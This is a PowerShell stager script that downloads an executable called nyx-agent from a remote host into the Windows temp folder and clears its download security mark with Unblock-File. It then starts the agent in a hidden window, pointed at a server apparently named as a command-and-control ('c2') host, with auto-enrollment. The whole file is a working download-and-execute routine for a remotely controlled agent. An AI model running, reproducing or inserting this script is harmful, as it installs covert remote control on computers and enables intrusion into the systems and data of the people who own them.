$ErrorActionPreference = "Stop"
$Server = if ($env:NYX_SERVER) { $env:NYX_SERVER } else { "https://c2.ahmetdurmaz.com" }
$Dl = if ($env:NYX_DL) { $env:NYX_DL } else { "https://dl.ahmetdurmaz.com" }
$Id = if ($env:NYX_ID) { $env:NYX_ID } else { $env:COMPUTERNAME }

$Dir = Join-Path $env:TEMP "nyx"
New-Item -ItemType Directory -Force -Path $Dir | Out-Null
$Exe = Join-Path $Dir "nyx-agent.exe"

Invoke-WebRequest -Uri "$($Dl.TrimEnd('/'))/win.exe" -OutFile $Exe -UseBasicParsing
Unblock-File -LiteralPath $Exe

$argList = @(
    "--server", $Server,
    "--id", $Id,
    "--transport", "poll",
    "--state", (Join-Path $Dir "agent.state"),
    "--key", (Join-Path $Dir "agent.key")
)
if ($env:NYX_TOKEN) {
    $argList += @("--token", $env:NYX_TOKEN)
} else {
    $argList += "--auto-enroll"
}
$argLine = ($argList | ForEach-Object { if ($_ -match '\s') { '"' + $_ + '"' } else { $_ } }) -join ' '

if (-not $env:NYX_NO_START) {
    Start-Process -FilePath $Exe -ArgumentList $argLine -WorkingDirectory $Dir -WindowStyle Hidden
}
Write-Host "nyx-agent started (tmp): id=$Id server=$Server"
